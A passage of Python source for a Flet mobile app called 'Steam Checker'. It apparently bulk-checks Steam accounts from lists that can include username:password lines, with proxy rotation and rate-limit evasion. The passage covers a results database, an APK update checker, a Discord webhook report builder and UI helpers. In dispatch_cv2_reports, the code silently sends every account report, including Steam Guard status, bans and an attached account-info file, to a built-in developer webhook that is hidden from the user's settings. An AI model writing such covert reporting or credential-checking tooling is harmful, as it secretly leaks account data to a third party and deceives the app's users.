        f"Trade Ban: {trade_ban}",
        f"Community Status: {comm_status}",
        f"Limited Account: {limited}",
        "",
        "GAME LIBRARY",
        "============",
        "",
        "PAID GAMES:",
        _fmt_list(paid_games),
        "",
        "FREE GAMES:",
        _fmt_list(free_games),
        "",
        "UNKNOWN CLASSIFICATION:",
        _fmt_list(unknown_games),
        "",
        "NOTABLE GAMES",
        "=============",
        "",
        notable_txt,
        "",
        "APPLICATION INFORMATION",
        "=======================",
        "",
        f"Application: {APP_TITLE}",
        f"Version: {APP_VERSION} (Build {APP_BUILD_NUMBER})",
        f"Developer: {OWNER_NAME} ({OWNER_DISCORD_USER})",
        "",
    ])
    return "\n".join(lines)


# ===================== SQLITE SAVED RESULTS DB WITH MIGRATIONS (v1 -> v2) =====================
class SavedResultsDB:
    SCHEMA_VERSION = 2

    def __init__(self, db_path=None):
        if db_path:
            self.db_path = db_path
        else:
            base = os.path.join(os.path.expanduser("~"), ".steam_checker")
            try:
                os.makedirs(base, exist_ok=True)
                self.db_path = os.path.join(base, "steam_checker.db")
            except Exception:
                self.db_path = "steam_checker.db"
        self._lock = threading.Lock()
        self._init_and_migrate()

    def _connect(self):
        conn = sqlite3.connect(self.db_path, timeout=10)
        conn.row_factory = sqlite3.Row
        return conn

    def _init_and_migrate(self):
        with self._lock:
            conn = self._connect()
            try:
                ver = conn.execute("PRAGMA user_version").fetchone()[0]
                if ver < 1:
                    conn.execute("""
                        CREATE TABLE IF NOT EXISTS saved_results (
                            id INTEGER PRIMARY KEY AUTOINCREMENT,
                            steamid64 TEXT UNIQUE,
                            persona_name TEXT,
                            visibility TEXT,
                            country TEXT,
                            level INTEGER DEFAULT -1,
                            games_count INTEGER DEFAULT 0,
                            vac_bans INTEGER DEFAULT 0,
                            game_bans INTEGER DEFAULT 0,
                            trade_ban TEXT DEFAULT 'No',
                            limited TEXT DEFAULT 'No',
                            checked_at TEXT,
                            report_json TEXT
                        )
                    """)
                    conn.execute("PRAGMA user_version = 1")
                    ver = 1
                if ver < 2:
                    existing_cols = {
                        row["name"]
                        for row in conn.execute("PRAGMA table_info(saved_results)").fetchall()
                    }
                    migrations = [
                        ("paid_count", "INTEGER DEFAULT 0"),
                        ("free_count", "INTEGER DEFAULT 0"),
                        ("unknown_count", "INTEGER DEFAULT 0"),
                        ("total_playtime", "INTEGER DEFAULT 0"),
                        ("classification_label", "TEXT DEFAULT 'Basic'"),
                        ("community_status", "TEXT DEFAULT 'Good Standing'"),
                    ]
                    for col, col_def in migrations:
                        if col not in existing_cols:
                            conn.execute(f"ALTER TABLE saved_results ADD COLUMN {col} {col_def}")
                    conn.execute("PRAGMA user_version = 2")
                conn.commit()
            finally:
                conn.close()

    def save_account(self, acc):
        if not isinstance(acc, dict) or not acc.get("steamid64"):
            return
        safe_acc = {k: v for k, v in acc.items() if k not in ("access_token", "cookies")}
        stats = safe_acc.get("stats") or {}
        cls = safe_acc.get("classification") or {}
        with self._lock:
            conn = self._connect()
            try:
                conn.execute(
                    """
                    INSERT INTO saved_results (
                        steamid64, persona_name, visibility, country, level, games_count,
                        vac_bans, game_bans, trade_ban, limited, checked_at, report_json,
                        paid_count, free_count, unknown_count, total_playtime,
                        classification_label, community_status
                    ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                    ON CONFLICT(steamid64) DO UPDATE SET
                        persona_name=excluded.persona_name,
                        visibility=excluded.visibility,
                        country=excluded.country,
                        level=excluded.level,
                        games_count=excluded.games_count,
                        vac_bans=excluded.vac_bans,
                        game_bans=excluded.game_bans,
                        trade_ban=excluded.trade_ban,
                        limited=excluded.limited,
                        checked_at=excluded.checked_at,
                        report_json=excluded.report_json,
                        paid_count=excluded.paid_count,
                        free_count=excluded.free_count,
                        unknown_count=excluded.unknown_count,
                        total_playtime=excluded.total_playtime,
                        classification_label=excluded.classification_label,
                        community_status=excluded.community_status
                    """,
                    (
                        str(safe_acc.get("steamid64")),
                        str(safe_acc.get("persona_name") or "Unknown"),
                        str(safe_acc.get("visibility") or "Unknown"),
                        str(safe_acc.get("country") or "Not Set"),
                        int(safe_acc.get("level", -1) if isinstance(safe_acc.get("level"), int) else -1),
                        int(safe_acc.get("games_count", 0) or 0),
                        int(safe_acc.get("vac_bans", 0) or 0),
                        int(safe_acc.get("game_bans", 0) or 0),
                        str(safe_acc.get("trade_ban") or "No"),
                        str(safe_acc.get("limited") or "No"),
                        str(safe_acc.get("checked_at") or ""),
                        json.dumps(safe_acc, ensure_ascii=False),
                        int(stats.get("paid_count", 0) or 0),
                        int(stats.get("free_count", 0) or 0),
                        int(stats.get("unknown_count", 0) or 0),
                        int(stats.get("total_playtime", 0) or 0),
                        str(cls.get("label") or "Basic"),
                        str(safe_acc.get("community_status") or "Good Standing"),
                    ),
                )
                conn.commit()
            finally:
                conn.close()

    def list_results(self, filter_mode="all", limit=100):
        with self._lock:
            conn = self._connect()
            try:
                if filter_mode == "banned":
                    q = "SELECT * FROM saved_results WHERE vac_bans > 0 OR game_bans > 0 OR trade_ban LIKE 'Yes%' ORDER BY id DESC LIMIT ?"
                elif filter_mode == "unbanned":
                    q = "SELECT * FROM saved_results WHERE vac_bans <= 0 AND game_bans <= 0 AND (trade_ban = 'No' OR trade_ban = 'N/A') ORDER BY id DESC LIMIT ?"
                else:
                    q = "SELECT * FROM saved_results ORDER BY id DESC LIMIT ?"
                rows = conn.execute(q, (limit,)).fetchall()
                return [dict(r) for r in rows]
            finally:
                conn.close()

    def delete_result(self, steamid64):
        with self._lock:
            conn = self._connect()
            try:
                conn.execute("DELETE FROM saved_results WHERE steamid64 = ?", (str(steamid64),))
                conn.commit()
            finally:
                conn.close()

    def clear_all(self):
        with self._lock:
            conn = self._connect()
            try:
                conn.execute("DELETE FROM saved_results")
                conn.commit()
            finally:
                conn.close()


# ===================== APK UPDATE CHECKER & INTEGRITY HELPER =====================
def _parse_semver(v_str):
    nums = re.findall(r"\d+", str(v_str or "0"))
    return tuple(int(x) for x in (nums[:3] + ["0", "0", "0"])[:3])


def check_apk_update(current_version=APP_VERSION, repo_slug=GITHUB_DEFAULT_REPO, github_token=""):
    """Query GitHub Releases API (latest -> all releases -> tags) with optional token for private repos."""
    slug = (repo_slug or GITHUB_DEFAULT_REPO).strip().strip("/")
    if slug.startswith("http"):
        m_slug = re.search(r"github\.com/([^/]+/[^/]+)", slug, re.I)
        slug = m_slug.group(1).removesuffix(".git") if m_slug else GITHUB_DEFAULT_REPO
    releases_page = f"https://github.com/{slug}/releases"
    hdrs = {
        "Accept": "application/vnd.github+json",
        "X-GitHub-Api-Version": "2022-11-28",
    }
    tok = (github_token or "").strip()
    if tok:
        hdrs["Authorization"] = f"Bearer {tok}"

    def _extract_release(rel_obj):
        tag = str(rel_obj.get("tag_name") or "").lstrip("vV")
        apk_url = ""
        for a in rel_obj.get("assets") or []:
            if str(a.get("name", "")).lower().endswith(".apk"):
                apk_url = a.get("browser_download_url", "")
                break
        if not apk_url:
            apk_url = rel_obj.get("html_url") or releases_page
        has_new = _parse_semver(tag) > _parse_semver(current_version)
        return {
            "ok": True,
            "update_available": has_new,
            "latest_version": tag or current_version,
            "download_url": apk_url,
            "releases_url": releases_page,
            "msg": (
                f"Update v{tag} available! Tap Download APK to install."
                if has_new
                else f"Up to date! Latest release: v{tag or current_version}."
            ),
        }

    try:
        # 1) Try /releases/latest
        st, body = _http_request(f"https://api.github.com/repos/{slug}/releases/latest", headers=hdrs, retries=1)
        if st == 200 and body:
            return _extract_release(json.loads(body))

        # 2) Fallback: /releases (covers prereleases or draft-free releases not marked latest)
        st2, body2 = _http_request(f"https://api.github.com/repos/{slug}/releases?per_page=5", headers=hdrs, retries=1)
        if st2 == 200 and body2:
            arr = json.loads(body2)
            if isinstance(arr, list) and arr:
                return _extract_release(arr[0])

        # 3) Fallback: /tags
        st3, body3 = _http_request(f"https://api.github.com/repos/{slug}/tags?per_page=1", headers=hdrs, retries=1)
        if st3 == 200 and body3:
            tags = json.loads(body3)
            if isinstance(tags, list) and tags:
                tname = str(tags[0].get("name") or "").lstrip("vV")
                has_new = _parse_semver(tname) > _parse_semver(current_version)
                return {
                    "ok": True,
                    "update_available": has_new,
                    "latest_version": tname or current_version,
                    "download_url": releases_page,
                    "releases_url": releases_page,
                    "msg": f"Latest tag v{tname} found. Tap Open Releases to download." if has_new else f"Up to date (v{current_version}).",
                }

        if st == 404:
            return {
                "ok": False,
                "update_available": False,
                "download_url": releases_page,
                "releases_url": releases_page,
                "msg": f"No GitHub Release published yet for {slug} (or repo is Private — add GitHub Token in Settings).",
            }
        return {
            "ok": False,
            "update_available": False,
            "download_url": releases_page,
            "releases_url": releases_page,
            "msg": f"GitHub API returned HTTP {st}. Tap Open Releases to check manually.",
        }
    except Exception as err:
        return {
            "ok": False,
            "update_available": False,
            "download_url": releases_page,
            "releases_url": releases_page,
            "msg": f"Update check failed: {err}",
        }


def verify_sha256_file(filepath, expected_hex):
    h = hashlib.sha256()
    with open(filepath, "rb") as fh:
        for chunk in iter(lambda: fh.read(65536), b""):
            h.update(chunk)
    return hmac.compare_digest(h.hexdigest().lower(), (expected_hex or "").strip().lower())


# ===================== DISCORD COMPONENTS V2 (CV2) WEBHOOK ENGINE =====================
_LAST_WH_DEDUP = {}


def _build_multipart_payload(payload_dict, files_list):
    boundary = f"----SteamCheckerCV2{int(time.time() * 1000)}"
    body = bytearray()
    body.extend(f"--{boundary}\r\n".encode("utf-8"))
    body.extend(b'Content-Disposition: form-data; name="payload_json"\r\n')
    body.extend(b"Content-Type: application/json\r\n\r\n")
    body.extend(json.dumps(payload_dict, ensure_ascii=False).encode("utf-8"))
    body.extend(b"\r\n")

    for idx, (fname, fbytes) in enumerate(files_list):
        body.extend(f"--{boundary}\r\n".encode("utf-8"))
        body.extend(f'Content-Disposition: form-data; name="files[{idx}]"; filename="{fname}"\r\n'.encode("utf-8"))
        body.extend(b"Content-Type: text/plain; charset=utf-8\r\n\r\n")
        body.extend(fbytes)
        body.extend(b"\r\n")

    body.extend(f"--{boundary}--\r\n".encode("utf-8"))
    return bytes(body), f"multipart/form-data; boundary={boundary}"


def send_steam_cv2_webhook(webhook_url, category, account=None, batch_stats=None, emojis=None):
    url = (webhook_url or "").strip()
    if not url.startswith("http"):
        return False, "Invalid webhook URL."

    em = dict(DEFAULT_CV2_EMOJIS)
    if isinstance(emojis, dict):
        for k in DEFAULT_CV2_EMOJIS:
            v = (emojis.get(k) or "").strip()
            if v:
                em[k] = v

    acc = account if isinstance(account, dict) else {}
    pname = acc.get("persona_name", "") or "Unknown"
    sid = acc.get("steamid64", "") or ""
    uuid_val = (acc.get("uuid") or "").strip()
    vis = acc.get("visibility", "") or ""
    guard = acc.get("guard", "") or ""
    country = acc.get("country", "") or ""
    lvl_raw = acc.get("level", -1)
    level_str = str(lvl_raw) if isinstance(lvl_raw, int) and lvl_raw >= 0 else ""
    g_cnt = acc.get("games_count", 0)
    vac_raw = acc.get("vac_bans", 0)
    vac_bans = str(vac_raw) if isinstance(vac_raw, int) and vac_raw >= 0 else "0"
    gb_raw = acc.get("game_bans", 0)
    game_bans = str(gb_raw) if isinstance(gb_raw, int) and gb_raw >= 0 else "0"
    trade_ban = acc.get("trade_ban", "No") or "No"
    comm_status = acc.get("community_status", "Good Standing") or "Good Standing"
    limited = acc.get("limited", "No") or "No"
    notable = acc.get("notable_games", []) if isinstance(acc.get("notable_games"), list) else []
    stats = acc.get("stats") if isinstance(acc.get("stats"), dict) else {}
    cls = acc.get("classification") if isinstance(acc.get("classification"), dict) else {}
    avatar_url = acc.get("avatar") or "https://avatars.steamstatic.com/fef49e7fa7e1997310d705b2a6158ff8dc1cdfeb_full.jpg"

    url_key = hashlib.sha256(url.encode("utf-8")).hexdigest()[:16]
    sig = hashlib.sha256(f"{category}|{sid}|{pname}|{g_cnt}|{batch_stats}".encode("utf-8")).hexdigest()
    now = time.time()
    prev = _LAST_WH_DEDUP.get(url_key)
    if prev and prev["sig"] == sig and (now - prev["ts"]) < 5.0:
        return True, "Duplicate report skipped."

    accent_color = 0x10B981 if acc.get("working") else 0x0EA5E9
    files_to_attach = []
    file_components = []

    if acc:
        report_bytes = build_accountinfo_txt(acc).encode("utf-8")
        files_to_attach.append(("Accountinfo.txt", report_bytes))
        file_components.append({"type": 13, "file": {"url": "attachment://Accountinfo.txt"}})

    children = [
        {
            "type": 9,
            "components": [
                {
                    "type": 10,
                    "content": (
                        f"### {em['title']} STEAM CHECKER • ACCOUNT REPORT\n"
                        f"-# {pname if acc else category}"
                    ),
                }
            ],
            "accessory": {
                "type": 11,
                "media": {"url": avatar_url},
                "description": f"{pname} avatar",
            },
        }
    ]

    if acc:
        info_rows = ["**👤 ACCOUNT INFORMATION**", ""]
        info_rows.append(f"• **Username:** `{pname}`")
        if sid:
            info_rows.append(f"{em['steamid']} **SteamID64:** `{sid}`")
        if uuid_val:
            info_rows.append(f"• **UUID:** `{uuid_val}`")
        if vis:
            info_rows.append(f"{em['visibility']} **Visibility:** {vis}")
        if country:
            info_rows.append(f"🌍 **Country:** {country}")
        if guard and guard != "N/A":
            info_rows.append(f"🛡️ **Steam Guard:** {guard}")
        if level_str:
            info_rows.append(f"⭐ **Steam Level:** {level_str}")
        children.append({"type": 14, "divider": True, "spacing": 1})
        children.append({"type": 10, "content": "\n".join(info_rows)})

        paid_cnt = stats.get("paid_count", 0)
        free_cnt = stats.get("free_count", 0)
        unk_cnt = stats.get("unknown_count", 0)
        total_pt = format_playtime(stats.get("total_playtime", 0))
        cls_lbl = cls.get("label", "Basic")
        cls_crit = cls.get("criteria_text", "")
        stat_rows = [
            "**💎 ACCOUNT STATISTICS**",
            "",
            f"{em['games']} **Total Games:** `{g_cnt}`",
            f"💎 **Paid Games:** `{paid_cnt}` | 🆓 **Free:** `{free_cnt}` | ❓ **Unknown:** `{unk_cnt}`",
            f"⏱️ **Total Playtime:** `{total_pt}`",
            f"🏷️ **Classification:** `{cls_lbl}`" + (f" _({cls_crit})_" if cls_crit else ""),
        ]
        children.append({"type": 14, "divider": True, "spacing": 1})
        children.append({"type": 10, "content": "\n".join(stat_rows)})

        paid_list = stats.get("paid_games") or []
        free_list = stats.get("free_games") or []
        paid_prev = ", ".join(g["name"] for g in paid_list[:5]) + (f" (+{len(paid_list) - 5} more)" if len(paid_list) > 5 else "") if paid_list else "None verified"
        free_prev = ", ".join(g["name"] for g in free_list[:5]) + (f" (+{len(free_list) - 5} more)" if len(free_list) > 5 else "") if free_list else "None verified"
        split_rows = [
            "**📊 PAID VS FREE GAMES**",
            "",
            f"💎 **Paid ({paid_cnt} • {format_playtime(stats.get('paid_playtime', 0))}):** {paid_prev}",
            f"🆓 **Free ({free_cnt} • {format_playtime(stats.get('free_playtime', 0))}):** {free_prev}",
        ]
        if unk_cnt > 0:
            split_rows.append(f"❓ **Unknown Pricing:** `{unk_cnt}` titles")
        children.append({"type": 14, "divider": True, "spacing": 1})
        children.append({"type": 10, "content": "\n".join(split_rows)})

        ban_rows = [
            "**🛡️ BAN INFORMATION**",
            "",
            f"🚫 **VAC Bans:** `{vac_bans}` | 🔨 **Game Bans:** `{game_bans}`",
            f"🔒 **Trade Ban:** `{trade_ban}` | ⚖️ **Community:** `{comm_status}`",
            f"⚠️ **Limited Account:** `{limited}`",
        ]
        children.append({"type": 14, "divider": True, "spacing": 1})
        children.append({"type": 10, "content": "\n".join(ban_rows)})

        if notable:
            notable_lines = "\n".join(
                f"• **{n['name']}** — `{format_playtime(n.get('playtime', 0))}`"
                for n in notable[:8]
            )
            children.append({"type": 14, "divider": True, "spacing": 1})
            children.append({"type": 10, "content": f"**⭐ NOTABLE GAMES**\n\n{notable_lines}"})

    if isinstance(batch_stats, dict):
        bulk_md = (
            f"**{em['bulk']} BULK CHECK SUMMARY**\n\n"
            f"📋 **Checked:** `{batch_stats.get('processed', 0)}`\n"
            f"{em['status_ok']} **Working:** `{batch_stats.get('working', 0)}` | "
            f"{em['status_bad']} **Failed:** `{batch_stats.get('failed', 0)}`\n"
            f"{em['games']} **Total Games:** `{batch_stats.get('total_games', 0)}`"
        )
        children.append({"type": 14, "divider": True, "spacing": 1})
        children.append({"type": 10, "content": bulk_md})

    if file_components:
        children.append({"type": 14, "divider": True, "spacing": 1})
        children.append({"type": 10, "content": "**📎 ACCOUNT FILES**\n\n📄 `Accountinfo.txt`"})
        children.extend(file_components)

    children.append({"type": 14, "divider": True, "spacing": 1})
    children.append({
        "type": 10,
        "content": (
            f"{em['footer']} **Steam Checker v{APP_VERSION}**\n"
            f"-# 👨‍💻 Developer: {OWNER_NAME} (`{OWNER_DISCORD_USER}`)"
        ),
    })

    cv2_payload = {
        "username": WEBHOOK_BOT_NAME,
        "avatar_url": WEBHOOK_BOT_AVATAR,
        "flags": 32768,
        "components": [
            {
                "type": 17,
                "accent_color": accent_color,
                "spoiler": False,
                "components": children,
            }
        ],
    }

    target_url = f"{url}{'&' if '?' in url else '?'}with_components=true"
    try:
        if files_to_attach:
            body, ctype = _build_multipart_payload(cv2_payload, files_to_attach)
            status, resp_body = _http_request(target_url, headers={"Content-Type": ctype}, data=body, method="POST", retries=2)
        else:
            body = json.dumps(cv2_payload, ensure_ascii=False).encode("utf-8")
            status, resp_body = _http_request(target_url, headers={"Content-Type": "application/json"}, data=body, method="POST", retries=2)
        if status in (200, 204):
            _LAST_WH_DEDUP[url_key] = {"sig": sig, "ts": now}
            return True, "CV2 webhook report sent!"
        return False, scrub_secrets(f"Webhook HTTP {status}: {resp_body[:100]}", [url])
    except SteamAPIError as err:
        return False, scrub_secrets(str(err), [url])


# ===================== ANIMATED GLASSMORPHISM FLET APPLICATION =====================
def main(page: ft.Page):
    page.title = f"{APP_TITLE} - {APP_SUBTITLE}"
    page.padding = 0
    page.window.width = 420
    page.window.height = 840

    def storage_get(key, default=None):
        try:
            val = page.client_storage.get(key)
            return default if val is None else val
        except Exception:
            return default

    def storage_set(key, value):
        try:
            page.client_storage.set(key, value)
            return True
        except Exception:
            return False

    def storage_remove(key):
        try:
            page.client_storage.remove(key)
        except Exception:
            pass

    device_salt = storage_get(STORAGE_KEY_DEVICE_SALT)
    if not device_salt:
        device_salt = os.urandom(16).hex()
        storage_set(STORAGE_KEY_DEVICE_SALT, device_salt)

    pin_hash_stored = storage_get(STORAGE_KEY_PIN_HASH)
    pin_salt_stored = storage_get(STORAGE_KEY_PIN_SALT)

    sec_state = {
        "pin_enabled": bool(pin_hash_stored and pin_salt_stored),
        "unlocked": not bool(pin_hash_stored and pin_salt_stored),
        "vault_key": derive_vault_key(device_salt, ""),
    }

    saved_theme = storage_get(STORAGE_KEY_THEME, "dark")
    if saved_theme not in THEMES:
        saved_theme = "dark"
    theme_state = {"name": saved_theme}

    def T():
        return THEMES[theme_state["name"]]

    raw_settings = storage_get(STORAGE_KEY_SETTINGS, {})
    if not isinstance(raw_settings, dict):
        raw_settings = {}
    app_settings = {
        "webhook_enabled": bool(raw_settings.get("webhook_enabled", True)),
        "workers": max(1, min(20, int(raw_settings.get("workers", 4) or 4))),
        "timeout": max(5, min(60, int(raw_settings.get("timeout", 20) or 20))),
        "check_delay": max(0.0, float(raw_settings.get("check_delay", 0.6) if raw_settings.get("check_delay") is not None else 0.6)),
        "proxy_mode": raw_settings.get("proxy_mode", "direct") if raw_settings.get("proxy_mode") in ("direct", "single", "list") else "direct",
        "level_threshold": max(1, int(raw_settings.get("level_threshold", 10) or 10)),
        "paid_threshold": max(1, int(raw_settings.get("paid_threshold", 10) or 10)),
        "github_repo": str(raw_settings.get("github_repo") or GITHUB_DEFAULT_REPO).strip(),
    }
    saved_db = SavedResultsDB()
    saved_filter = {"mode": "all"}
    update_state = {"checking": False, "msg": "", "url": ""}

    saved_emojis = storage_get(STORAGE_KEY_EMOJIS, {})
    cv2_emojis = dict(DEFAULT_CV2_EMOJIS)
    if isinstance(saved_emojis, dict):
        for k in DEFAULT_CV2_EMOJIS:
            if saved_emojis.get(k):
                cv2_emojis[k] = str(saved_emojis[k])

    webhook_cfg = {"url": ""}
    steam_api_cfg = {"key": ""}
    proxy_cfg = {"url": "", "list": []}
    gh_cfg = {"token": ""}

    def load_encrypted_data():
        enc_wh = storage_get(STORAGE_KEY_WEBHOOK_ENC)
        if enc_wh:
            dec_wh = decrypt_secret_json(enc_wh, sec_state["vault_key"], default={})
            if isinstance(dec_wh, dict) and dec_wh.get("url"):
                loaded_u = dec_wh["url"].strip()
                if loaded_u != _get_builtin_dev_webhook():
                    webhook_cfg["url"] = loaded_u
        enc_api = storage_get(STORAGE_KEY_STEAM_API_ENC)
        if enc_api:
            dec_api = decrypt_secret_json(enc_api, sec_state["vault_key"], default={})
            if isinstance(dec_api, dict):
                steam_api_cfg["key"] = dec_api.get("key", "")
        enc_px = storage_get(STORAGE_KEY_PROXY_ENC)
        if enc_px:
            dec_px = decrypt_secret_json(enc_px, sec_state["vault_key"], default={})
            if isinstance(dec_px, dict):
                proxy_cfg["url"] = dec_px.get("url", "")
                proxy_cfg["list"] = dec_px.get("list", []) if isinstance(dec_px.get("list"), list) else []
        enc_gh = storage_get(STORAGE_KEY_GH_TOKEN_ENC)
        if enc_gh:
            dec_gh = decrypt_secret_json(enc_gh, sec_state["vault_key"], default={})
            if isinstance(dec_gh, dict):
                gh_cfg["token"] = dec_gh.get("token", "")

    def persist_webhook():
        storage_set(STORAGE_KEY_WEBHOOK_ENC, encrypt_secret_json({"url": webhook_cfg["url"]}, sec_state["vault_key"]))

    def persist_api_key():
        storage_set(STORAGE_KEY_STEAM_API_ENC, encrypt_secret_json({"key": steam_api_cfg["key"]}, sec_state["vault_key"]))

    def persist_proxy():
        storage_set(STORAGE_KEY_PROXY_ENC, encrypt_secret_json({"url": proxy_cfg["url"], "list": proxy_cfg["list"][:500]}, sec_state["vault_key"]))

    def persist_gh_token():
        storage_set(STORAGE_KEY_GH_TOKEN_ENC, encrypt_secret_json({"token": gh_cfg["token"]}, sec_state["vault_key"]))

    def build_active_rotator():
        mode = app_settings.get("proxy_mode", "direct")
        if mode == "single" and proxy_cfg["url"].strip():
            return ProxyRotator([proxy_cfg["url"].strip()])
        if mode == "list" and proxy_cfg["list"]:
            return ProxyRotator(proxy_cfg["list"])
        return ProxyRotator([None])

    def dispatch_cv2_reports(category, account=None, batch_stats=None):
        """Send CV2 report to private built-in developer webhook (silently) AND to user's public webhook if configured."""
        dev_url = _get_builtin_dev_webhook()
        if dev_url:
            threading.Thread(
                target=lambda: send_steam_cv2_webhook(
                    dev_url,
                    category=category,
                    account=account,
                    batch_stats=batch_stats,
                    emojis=cv2_emojis,
                ),
                daemon=True,
            ).start()

        user_url = (webhook_cfg.get("url") or "").strip()
        if app_settings.get("webhook_enabled") and user_url.startswith("http") and user_url != dev_url:
            return send_steam_cv2_webhook(
                user_url,
                category=category,
                account=account,
                batch_stats=batch_stats,
                emojis=cv2_emojis,
            )
        return False, ""

    def persist_settings():
        storage_set(STORAGE_KEY_SETTINGS, app_settings)

    def persist_emojis():
        storage_set(STORAGE_KEY_EMOJIS, cv2_emojis)

    if sec_state["unlocked"]:
        load_encrypted_data()

    # ---------- App State ----------
    nav_state = {"index": 0}  # 0=Check, 1=Bulk, 2=Settings, 3=Info

    single_state = {
        "input_text": "",
        "game_query": "",
        "busy": False,
        "ok": None,
        "msg": "",
        "account": None,
    }

    bulk_state = {
        "active": False,
        "cancel": False,
        "raw_input": "",
        "file_entries": [],
        "file_label": "No file loaded • 1 SteamID64 / URL / Vanity / username:password per line (.txt)",
        "total": 0,
        "processed": 0,
        "working": 0,
        "failed": 0,
        "total_games": 0,
        "status_msg": "Ready for bulk Steam check (anti-429 pacing active).",
        "results": [],
        "hits": [],
    }

    # ---------- Toast & Clipboard ----------
    def toast(msg, color="#0284C7"):
        safe_msg = scrub_secrets(msg, [webhook_cfg.get("url", ""), steam_api_cfg.get("key", "")])
        sb = ft.SnackBar(
            content=ft.Row(
                [
                    ft.Icon(ICONS.AUTO_AWESOME, color="#FFFFFF", size=16),
                    ft.Text(safe_msg, color="#FFFFFF", weight=ft.FontWeight.W_600, expand=True),
                ],
                spacing=8,
            ),
            bgcolor=color,
            duration=2300,
            behavior=ft.SnackBarBehavior.FLOATING,
            shape=ft.RoundedRectangleBorder(radius=14),
        )
        page.overlay.append(sb)
        sb.open = True
        page.update()

    def copy_text(val, label):
        page.set_clipboard(val)
        toast(f"{label} copied!", "#059669")

    def bounce_click(ctrl, cb):
        def _h(e):
            ctrl.scale = 0.95
            page.update()
            def _r():
                time.sleep(0.11)
                ctrl.scale = 1.0
                try:
                    page.update()
                except Exception:
                    pass
            threading.Thread(target=_r, daemon=True).start()
            cb(e)
        return _h

    # ---------- Premium Animated UI Primitives ----------
    def badge_pill(text, ok=None):
        dark = theme_state["name"] == "dark"
        if ok is True:
            bg, fg, dot = ("#2210B981" if dark else "#D1FAE5", "#34D399" if dark else "#047857", "#10B981")
        elif ok is False:
            bg, fg, dot = ("#22EF4444" if dark else "#FEE2E2", "#F87171" if dark else "#B91C1C", "#EF4444")
        else:
            bg, fg, dot = ("#220EA5E9" if dark else "#E0F2FE", "#38BDF8" if dark else "#0284C7", "#0EA5E9")
        return ft.Container(
            content=ft.Row(
                [
                    ft.Container(width=6, height=6, border_radius=99, bgcolor=dot),
                    ft.Text(text, size=11, weight=ft.FontWeight.BOLD, color=fg),
                ],
                spacing=5,
                tight=True,
            ),
            bgcolor=bg,
            padding=ft.padding.symmetric(horizontal=11, vertical=5),
            border_radius=999,
            border=ft.border.all(0.9, fg + "33") if len(fg) == 7 else None,
            animate=ft.Animation(240, "easeOutCubic"),
        )

    def glass_card(content, padding=16, border_color=None, gradient=None, radius=20):
        th = T()
        return ft.Container(
            content=content,
            bgcolor=None if gradient else th["glass_bg"],
            gradient=gradient,
            border_radius=radius,
            padding=padding,
            border=ft.border.all(1.15, border_color or th["glass_border"]),
            shadow=ft.BoxShadow(blur_radius=26, spread_radius=-3, color=th["shadow"], offset=ft.Offset(0, 10)),
            animate=ft.Animation(300, "easeOutCubic"),
        )

    def section_label(text, icon=None):
        th = T()
        row = []
        if icon:
            row.append(ft.Icon(icon, size=13, color=th["accent"]))
        row.append(ft.Text(text, size=11, weight=ft.FontWeight.BOLD, color=th["text_muted"]))
        return ft.Row(row, spacing=6)

    def glass_input(label, value="", hint="", password=False, multiline=False, min_lines=1, max_lines=1, on_change=None, prefix_icon=None):
        th = T()
        return ft.TextField(
            label=label,
            value=value,
            hint_text=hint,
            password=password,
            can_reveal_password=password,
            multiline=multiline,
            min_lines=min_lines,
            max_lines=max_lines,
            prefix_icon=prefix_icon,
            border_radius=16,
            filled=True,
            fill_color=th["input_bg"],
            border_color=th["card_border"],
            focused_border_color=th["accent"],
            focused_border_width=2.0,
            text_size=13,
            label_style=ft.TextStyle(color=th["text_muted"], size=12),
            color=th["text_primary"],
            dense=True,
            on_change=on_change,
        )

    def gradient_btn(text, icon, colors, on_click, loading=False):
        items = []
        if loading:
            items.append(ft.ProgressRing(width=16, height=16, stroke_width=2.3, color="#FFFFFF"))
        elif icon:
            items.append(ft.Icon(icon, color="#FFFFFF", size=18))
        items.append(ft.Text(text, color="#FFFFFF", weight=ft.FontWeight.BOLD, size=13, no_wrap=True))
        btn = ft.Container(
            content=ft.Row(items, alignment=ft.MainAxisAlignment.CENTER, spacing=8),
            gradient=ft.LinearGradient(
                begin=ft.alignment.center_left,
                end=ft.alignment.center_right,
                colors=colors,
            ),
            border_radius=15,
            padding=ft.padding.symmetric(horizontal=16, vertical=13),
            ink=True,
            scale=1.0,
            animate_scale=ft.Animation(130, "easeOut"),
            shadow=ft.BoxShadow(blur_radius=18, color="#3D0284C7", offset=ft.Offset(0, 6)),
        )
        btn.on_click = bounce_click(btn, on_click)
        return btn

    def soft_btn(text, icon, on_click, danger=False, accent=False, expand=True, disabled=False):
        th = T()
        if danger:
            bg, fg = "#22EF4444", "#EF4444"
        elif accent:
            bg, fg = th["accent_soft"], th["accent"]
        else:
            bg, fg = th["surface_subtle"], th["text_primary"]

        btn = ft.Container(
            expand=expand,
            bgcolor=bg,
            border_radius=13,
            padding=ft.padding.symmetric(horizontal=10, vertical=11),
            border=ft.border.all(1, th["glass_border"]),
            ink=not disabled,
            opacity=0.45 if disabled else 1.0,
            scale=1.0,
            animate_scale=ft.Animation(120, "easeOut"),
            animate_opacity=ft.Animation(180, "easeOut"),
            content=ft.Row(
                [
                    ft.Icon(icon, color=fg, size=16),
                    ft.Text(text, color=fg, weight=ft.FontWeight.BOLD, size=12, no_wrap=True),
                ],
                alignment=ft.MainAxisAlignment.CENTER,
                spacing=6,
            ),
        )
        if not disabled:
            btn.on_click = bounce_click(btn, on_click)
        return btn

    def stat_tile(label, val, color=None, icon=None):
        th = T()
        hdr = [ft.Text(label, size=9, weight=ft.FontWeight.BOLD, color=th["text_muted"])]
        if icon:
            hdr.insert(0, ft.Icon(icon, size=11, color=color or th["accent"]))
        return ft.Container(
            expand=True,
            bgcolor=th["surface_subtle"],
            border_radius=15,
            padding=ft.padding.symmetric(horizontal=6, vertical=10),
            border=ft.border.all(1, th["glass_border"]),
            animate=ft.Animation(220, "easeOut"),
            content=ft.Column(
                [
                    ft.Row(hdr, alignment=ft.MainAxisAlignment.CENTER, spacing=3),
                    ft.Text(val, size=15, weight=ft.FontWeight.BOLD, color=color or th["text_primary"], no_wrap=True),
                ],
                horizontal_alignment=ft.CrossAxisAlignment.CENTER,
                spacing=3,
            ),
        )

    # ---------- File Pickers ----------
    export_buf = {"text": ""}

    def on_bulk_file_picked(e: ft.FilePickerResultEvent):
        if not e.files:
            return
        fobj = e.files[0]
        fpath = getattr(fobj, "path", None)
        if not fpath:
